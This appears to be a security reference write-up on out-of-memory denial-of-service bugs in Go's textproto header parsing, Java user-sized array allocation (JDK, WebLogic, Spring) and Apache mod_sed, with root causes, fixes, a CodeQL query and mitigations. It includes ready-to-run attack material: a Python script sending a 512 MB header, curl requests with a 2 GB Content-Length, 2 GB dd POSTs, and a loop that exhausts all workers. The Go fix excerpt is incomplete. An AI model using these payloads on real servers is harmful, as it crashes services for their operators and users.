# User-Controlled Memory Allocation OOM Denial of Service

## Overview

DoS class where user-controlled input — header value, serialized integer, Content-Length, or large request body — directly governs server-side memory allocation before any size limit is applied. Single crafted request sufficient across all three variants documented here.

Three variants:
1. **Go `net/textproto` header parsing** — unbounded `[]byte` growth from long HTTP header (CVE-2023-45290)
2. **Java array/collection initialization** — user-supplied integer to `new T[n]` triggers `OutOfMemoryError` (CVE-2021-2344 / CVE-2021-2371 / CVE-2021-2376 / CVE-2021-2378 / Java SE 8u301)
3. **Apache `mod_sed` buffer doubling overflow** — 32-bit integer overflow in APR allocator at ~2 GB (CVE-2022-30522)

**Severity:** P2 High — process crash or OOM kill; single crafted request.

---

## Indicators of Vulnerability

- Go HTTP server below 1.22.1 / 1.21.8 with no reverse proxy enforcing header size limits
- Java application deserializing user-supplied data into `readInt()` → `new T[n]`, or accepting `byte[]` request bodies via Spring `ByteArrayHttpMessageConverter`
- Apache httpd 2.4.53 with `mod_sed` enabled, processing large bodies
- Any endpoint allocating buffer, array, or collection whose capacity derives from attacker-controlled input without bounds-checking

---

## Variant 1: Go HTTP Header Parsing OOM (net/textproto)

**CVE:** CVE-2023-45290
**Affected:** Go stdlib `net/textproto` — all versions before Go 1.22.1 / 1.21.8
**Also affected:** `net/http`, `net/smtp`, `net/mail`; third-party frameworks (Gin, Echo, Fiber, Chi)

### Root Cause

```
net/http.ReadRequest → textproto.Reader.ReadMIMEHeader → textproto.Reader.readLineSlice
```

```go
// Pre-fix: readLineSlice appends chunks with no size cap
func (r *Reader) readLineSlice() ([]byte, error) {
    var line []byte
    for {
        l, more, err := r.R.ReadLine()
        if line == nil && !more {
            return l, err
        }
        line = append(line, l...)  // unbounded growth
        if !more {
            break
        }
    }
    return line, nil
}
```

512 MB header value → 512 MB allocated before any handler or middleware runs. `http.Server.MaxHeaderBytes` limited total bytes but not per-line before fix.

### Fix (Go 1.22.1 / 1.21.8)

```go
const maxLineLength = 1 << 20 // 1 MB per line

func (r *Reader) readLineSlice(lim int64) ([]byte, error) {
    if int64(len(line)) > lim {
        return nil, ErrMessageTooLarge
    }
}
```

### Example Requests and Responses

```bash
# Fingerprint
curl -sI https://target.example.com/ | grep -i server

# Check version
strings /path/to/go-binary | grep 'go1\.'

# Low-impact probe — 10 MB header
time curl -H "X-Test: $(python3 -c 'print("A"*10000000)')" https://target.example.com/
# Patched: immediate 431; Vulnerable: hang or TCP reset
```

**Full OOM PoC:**
```python
import socket

def send_oom_request(host, port, header_size_mb=512):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    giant_value = 'A' * (header_size_mb * 1024 * 1024)
    request = (
        f'GET / HTTP/1.1\r\n'
        f'Host: {host}\r\n'
        f'X-Evil: {giant_value}\r\n'
        f'\r\n'
    )
    s.sendall(request.encode())
    s.close()

send_oom_request('target.example.com', 80, header_size_mb=512)
```

**CodeQL detection:**
```ql
import go

from CallExpr call, DataFlow::Node source, DataFlow::Node sink
where
  call.getTarget().hasQualifiedName("net/textproto", "Reader", "ReadMIMEHeader") and
  sink = DataFlow::exprNode(call.getReceiver()) and
  not exists(CallExpr limitCall |
    limitCall.getTarget().hasQualifiedName("io", "LimitReader") and
    DataFlow::localFlow(DataFlow::exprNode(limitCall), sink)
  )
select call, "textproto.Reader.ReadMIMEHeader called without io.LimitReader wrapping"
```

---

## Variant 2: Java Array/Collection Initialization OOM

**CVEs:** CVE-2021-2344, CVE-2021-2371, CVE-2021-2376, CVE-2021-2378 (WebLogic July 2021 CPU); Java SE 8u301
**Affected:** Java SE stdlib, Oracle WebLogic, Spring Framework (unfixed by design), Alibaba Sentinel

### Root Cause

```java
byte[] buffer = new byte[userControlledSize];   // array — one contiguous allocation
HashMap map   = new HashMap(userControlledSize); // collection — internal array allocation
```

`Integer.MAX_VALUE - 2` (2,147,483,645) → JVM requests ~2 GB → `OutOfMemoryError`. Extends `Error`, not `Exception` — not reliably catchable.

### Impact by Scope

| Scope | DoS Duration |
|-------|-------------|
| Instance or class field | Permanent — GC cannot reclaim while reference is live |
| Long-lived method | Duration of method call |
| Short method | Brief — GC reclaims quickly |

### Affected Patterns

**Java SE — `java.time.zone.ZoneRules` (fixed in 8u301)**
```java
int stdSize = in.readInt();
long[] stdTrans = new long[stdSize]; // no upper-bound check before fix
```

**Java SE — `java.awt.datatransfer.MimeType` (fixed in 8u301)**
```java
byte[] ba = new byte[in.readInt()]; // no upper-bound check before fix
```

**WebLogic — `com.tangosol.run.xml.SimpleDocument`**
```java
char[] chars = new char[cch]; // controllable from T3/IIOP stream
```

**Spring `ByteArrayHttpMessageConverter` (unfixed by design)**
```java
long contentLength = inputMessage.getHeaders().getContentLength();
ByteArrayOutputStream bos = new ByteArrayOutputStream((int) contentLength);
// Content-Length: 2147483647 → ~2 GB pre-allocation
```

### Example Requests and Responses

```bash
# Fingerprint Java servers
curl -sI https://target.example.com/ | grep -i "x-powered-by\|server"

# Spring ByteArrayHttpMessageConverter
curl -X POST https://target.example.com/api/upload \
  -H "Content-Type: application/octet-stream" \
  -H "Content-Length: 2147483647" \
  --data-binary $'\x00'
# Vulnerable: hang, 500, or OOM restart; Protected: 413

# WebLogic T3 exposure
nmap -p 7001,7002 target.example.com
```

---

## Variant 3: Apache mod_sed Buffer Overflow OOM

**CVE:** CVE-2022-30522
**Affected:** Apache httpd 2.4.53 (incomplete patch for CVE-2022-23943)
**Fixed:** Apache httpd 2.4.54

### Root Cause

```c
/* grow_buffer in sed1.c — Apache httpd 2.4.53 */
if (newsize < *cursize * 2) {
    newsize = *cursize * 2;   // doubles to minimize reallocations
}
newsize = (newsize + ((1 << 12) - 1)) & ~((1 << 12) - 1);  // 4 KB alignment

/* newsize is apr_size_t (uint32 on 32-bit APR builds) */
newbuffer = apr_pcalloc(pool, newsize);  // NULL on overflow → ap_abort_on_oom()
```

Buffer at ~2 GB → doubling requests 4 GB → wraps to 0 on 32-bit → `ap_abort_on_oom()` aborts worker.

**Vulnerable config:**
```apache
<Directory /var/www/html>
    AddOutputFilterByType Sed text/html
    InputSed "s/.*/Z/"
</Directory>
```

### Example Requests and Responses

```bash
# Check version (only 2.4.53 is vulnerable)
curl -sI https://target.example.com/ | grep -i server

# Check mod_sed in config
grep -r "Sed\|mod_sed" /etc/apache2/ /etc/httpd/

# Input filter attack — 2 GB POST
dd if=/dev/zero bs=1M count=2048 | curl -X POST -d @- http://target.example.com/endpoint

# Exhaust all workers
for i in $(seq 1 10); do
    dd if=/dev/zero bs=1M count=2048 | curl -X POST -d @- http://target.example.com/endpoint &
done
wait
```

---

## Validation and Impact Demonstration

### Variant 1: Go

**CONFIRM** (non-destructive, 10 MB):
```bash
time curl -H "X-Test: $(python3 -c 'print("A"*10000000)')" https://target.example.com/
# Patched: immediate 431, <1s; Vulnerable: hang/TCP reset
```

**EXPLOIT:** `send_oom_request('target.example.com', 80, header_size_mb=512)`

**POC evidence:** OOM kill in `/var/log/syslog`; Go version confirming < 1.22.1

### Variant 2: Java

**CONFIRM:**
```bash
curl -X POST https://target.example.com/api/upload \
  -H "Content-Type: application/octet-stream" \
  -H "Content-Length: 2147483647" \
  --data-binary $'\x00'
# Vulnerable: hang/500/OOM restart; Protected: 413
```

**POC evidence:** HTTP 500 or OOM log entry in WebLogic server logs

### Variant 3: Apache mod_sed

**CONFIRM:**
```bash
curl -sI http://target.example.com/ | grep -i server
# Must be "Apache/2.4.53"
grep -r "Sed\|mod_sed" /etc/apache2/ /etc/httpd/
```

**EXPLOIT:** `dd if=/dev/zero bs=1M count=2048 | curl -X POST -d @- http://target.example.com/endpoint`

**POC evidence:** Apache error log `child pid XXXX exit signal Aborted (6)`

---

## Key Takeaways

1. **Memory allocation gated by attacker input is always DoS primitive.** HTTP header, deserialized integer, Content-Length, or POST body — same outcome: unbounded allocation → OOM crash.
2. **Language-level error handling doesn't save you.** OOM kills arrive from OS kernel. Java `OutOfMemoryError` extends `Error`, not `Exception`. C-based runtimes call `abort()` on NULL allocation.
3. **Single-request severity.** All three variants crash with at most one request. Rate limiting and auth are ineffective — allocation occurs before handler logic.
4. **Reverse proxies as first line of defense.** nginx, Caddy, HAProxy enforce header/body size limits at edge, mitigating all three variants regardless of backend patch status.
5. **Scope of vulnerable allocation determines persistence.** Java instance field holding 2 GB persists until GC — potentially permanent DoS after attacker disconnects.
